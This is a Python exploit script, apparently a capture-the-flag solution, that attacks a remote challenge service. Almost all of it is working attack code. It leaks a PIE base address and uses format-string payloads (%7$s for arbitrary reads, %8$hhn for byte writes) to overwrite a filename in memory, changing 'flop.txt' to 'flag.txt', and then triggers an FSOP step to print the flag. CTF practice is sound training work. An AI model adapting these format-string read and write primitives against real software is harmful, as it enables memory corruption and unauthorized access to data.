#!/usr/bin/env python3
import socket
import re
import struct
import time

HOST = "challs.scriptsorcerers.xyz"
PORT = 10250

def p64(x):
    return struct.pack("<Q", x)

def recv_until(sock, token=b"Enter input: ", timeout=4):
    sock.settimeout(timeout)
    data = b""
    while token not in data:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
        except Exception:
            break
    return data

def send_line(sock, payload):
    print(f"[>] {payload!r}")
    sock.sendall(payload + b"\n")
    time.sleep(0.15)
    out = recv_until(sock)
    print(out.decode("latin-1", errors="replace"))
    return out

def leak_cstr(sock, addr):
    # len("%7$sEND!") == 8, so p64(addr) is arg7
    payload = b"%7$sEND!" + p64(addr)
    sock.sendall(payload + b"\n")
    time.sleep(0.15)
    out = recv_until(sock)
    if b"END!" not in out:
        return None
    return out.split(b"END!", 1)[0]

def write_byte(sock, addr, value):
    """
    Put addr at arg8 and write one byte using %8$hhn.

    arg6 = input[0:8]
    arg7 = input[8:16]
    arg8 = input[16:24]

    So we pad the format string to exactly 16 bytes, then append p64(addr).
    """
    fmt = f"%1${value}c%8$hhn".encode()
    if len(fmt) > 16:
        raise ValueError("format too long")

    payload = fmt + b"A" * (16 - len(fmt)) + p64(addr)

    if b"\n" in payload:
        raise ValueError("payload contains newline byte")

    sock.sendall(payload + b"\n")
    time.sleep(0.15)
    out = recv_until(sock)
    return out

def main():
    s = socket.create_connection((HOST, PORT), timeout=5)

    banner = recv_until(s)
    print(banner.decode("latin-1", errors="replace"), end="")

    m = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    if not m:
        print("[-] cannot parse gift")
        return

    gift = int(m.group(1), 16)
    base = gift - 0x4030

    print(f"[+] gift = {hex(gift)}")
    print(f"[+] PIE base = {hex(base)}")

    filename = base + 0x4010

    before = leak_cstr(s, filename)
    print(f"[+] before: {before!r}")

    print("[+] patching flop.txt -> flag.txt")
    write_byte(s, base + 0x4012, ord("a"))
    write_byte(s, base + 0x4013, ord("g"))

    after = leak_cstr(s, filename)
    print(f"[+] after: {after!r}")

    print("[+] triggering FSOP")
    s.sendall(b"FSOP\n")
    time.sleep(0.3)

    out = b""
    while True:
        try:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
            if b"}" in out:
                break
        except Exception:
            break

    print(out.decode("latin-1", errors="replace"))
    s.close()

if __name__ == "__main__":
    main()